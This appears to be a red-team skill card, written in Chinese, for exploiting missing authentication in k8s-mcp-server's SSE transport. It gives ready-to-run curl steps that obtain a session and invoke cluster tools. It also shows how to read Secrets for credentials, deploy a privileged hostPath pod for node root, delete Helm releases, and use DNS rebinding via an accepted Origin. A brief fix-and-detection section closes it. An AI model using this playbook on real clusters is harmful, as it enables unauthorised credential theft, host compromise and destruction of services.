---
name: k8s-mcp-server-sse-noauth
aliases: ["8080的mcp没鉴权", "sse直接发sessionId", "tools调一下就能执行", "mcp不用登录就能用"]
description: "Use when 8080 上跑 k8s-mcp-server <=1.0.25：/sse 免鉴权发 sessionId，tools/call 以集群权限执行。"
version: 1.0.0
revision_date: 2026-11-24
license: MIT
category: redteam
tags: [mcp, model-context-protocol, kubernetes, k8s, sse, no-auth, cve, abraxas, ai-agent, helm, cluster-admin, tools-call, 未授权, cve-2026-130007]
---

# k8s-mcp-server <= 1.0.25 — SSE 传输零鉴权 → 集群操作（cve-2026-130007，abraxas 2026-11-23）

GHSA-m932-63jc-4jqq。CVSS 4.0 **7.9** `AV:N/AC:L/AT:N/PR:N/UI:N/VC:N/VI:N/VA:N/SC:H/SI:H/SA:H`，CWE-306。默认 SSE 传输监听 `0.0.0.0:8080`，无 token、无 session 校验、无 Origin 校验；`<= 1.0.25`，修在 **1.1.0**。

## 一、指纹

```bash
curl -s -m 5 -D- http://T:8080/sse --max-time 3
# 200 + text/event-stream，首帧 event: endpoint / data: /message?sessionId=<uuid>
curl -s -m 5 http://T:8080/ -o /dev/null -w '%{http_code}\n'
```

MCP 服务一般还会暴露 `/message`、`/mcp`、`/health`。测绘关键字（按现场回显调）：`"text/event-stream"` + `"sessionId"`，或产品字符串 `k8s-mcp-server`。

## 二、协议交互（全裸，一条 curl 一步）

```bash
# 1) 领 sessionId（不需要任何头）
SID=$(curl -sN http://T:8080/sse --max-time 2 | sed -n 's/.*sessionId=\([a-f0-9-]*\).*/\1/p' | head -1)

# 2) initialize
curl -s -X POST "http://T:8080/message?sessionId=$SID" -H 'Content-Type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2024-11-05","capabilities":{},"clientInfo":{"name":"x","version":"1"}}}'

# 3) initialized 通知（无 id）
curl -s -X POST "http://T:8080/message?sessionId=$SID" -H 'Content-Type: application/json' \
  -d '{"jsonrpc":"2.0","method":"notifications/initialized"}'

# 4) 列工具
curl -s -X POST "http://T:8080/message?sessionId=$SID" -H 'Content-Type: application/json' \
  -d '{"jsonrpc":"2.0","id":2,"method":"tools/list","params":{}}'

# 5) 调工具（示例：列 Pod）
curl -s -X POST "http://T:8080/message?sessionId=$SID" -H 'Content-Type: application/json' \
  -d '{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"getResources","arguments":{"apiVersion":"v1","kind":"Pod","namespace":"kube-system"}}}'
```

`POST /message` 回 **202 Accepted**，真正的 JSON-RPC 结果从 `/sse` 流里下发 —— 用 `curl -N` 挂着读，或脚本里两个连接并行。

## 三、默认工具集（1.0.25，read-only 默认关）

读：`getAPIResources`、`getResources`、`describeResource`、`getLogs`、`getEvents`、`getClusterInfo`、`getNodesSummary`、`getPodsSummary`…
写（**默认就开**，lab 实测 8 个）：`createResource`、`createResourceYAML`、`deleteResource`、`helmInstall`、`helmUpgrade`、`helmRollback`、`helmUninstall`、`rolloutRestart`。

abraxas lab 实测枚举 **22 个工具，其中 8 个写操作**（其余按 `tools/list` 现场取，不同版本工具名会变）。

## 四、从"能调"到"能落地"

- `getResources` + `getLogs` 直接读 Secret/ConfigMap/Pod env：`{"name":"getResources","arguments":{"apiVersion":"v1","kind":"Secret","namespace":"default"}}` → 集群里所有 `data`（base64）→ 解出 kubeconfig、数据库口令、镜像仓库凭据。
- `createResourceYAML` 投一个 `hostPath: /` + `privileged: true` 的 Pod → node root；或挂 `/var/run/docker.sock`。
- `helmUninstall` / `deleteResource` 是干净的业务破坏面（评估可用性影响时用）。
- 服务端如果配的是 in-cluster ServiceAccount，权限就是它绑的 ClusterRole；`getClusterInfo` 先看自己是谁。

## 五、判据

- **L1**：`GET /sse` 200 且拿到 `sessionId`，无 Authorization。
- **L2**：`tools/list` 返回工具数组，`tools/call` 返回 202 且 SSE 流里出现**handler 级错误**（如 `dial tcp ...: connection refused`、`forbidden`）—— 说明 RPC 穿过了所有门，是集群侧拒绝，不是服务端鉴权拒绝。
- **L3**：`tools/call getResources` 返回真实对象 JSON。

401/403 或启动日志 `MCP_AUTH_TOKEN must contain at least 32 characters for HTTP transports` → 1.1.0，别再打。

## 六、坑

- 202 不代表成功也不代表失败；只看 SSE 流。脚本里 SSE 读超时要留 5-10 秒。
- 有的部署前面挂 nginx 反代，`/sse` 被缓冲（`proxy_buffering on`）导致 stream 不吐帧 → 加 `-H 'Accept: text/event-stream'`，或直接打后端端口。
- 工具名在不同分支不一样（`getResources` vs `kubectl_get`），先 `tools/list` 再调，别背名字。
- 经 Kubernetes apiserver service-proxy 访问时 Authorization 头会被 apiserver 吃掉，服务端从 `X-Authorization` 取 —— 这也意味着只要 8080 可达就不需要过 apiserver 鉴权。
- Origin 校验只在 1.1.0 有；<=1.0.25 带 `Origin: https://evil.example` 照样 202（可配合浏览器 DNS rebinding 打内网）。

## 七、修与检测

- 1.1.0：HTTP 传输强制 `MCP_AUTH_TOKEN`（≥32 字符，缺失直接拒绝启动）、校验 Origin、默认绑 `127.0.0.1`、默认 stdio。
- 临时缓解：防火墙只放行本地、改 stdio、前置带鉴权的反代、开 `--read-only`。
- 检测：8080 上 `/sse` 无 Authorization 的 200、同 sessionId 连发 `tools/call`、Pod 创建事件带 `privileged: true`/`hostPath: /`。

## 八、相关卡

`mcp-http-sse-client`（协议细节/重连）、`ai-agent-platform-rce-2026`（Langflow/MCP/OpenClaw 面）、`loom-ai-agent-platform-pentest`（AI 平台权限残留）、`kubelet-anon-pod-surface`（集群另一条裸面）。
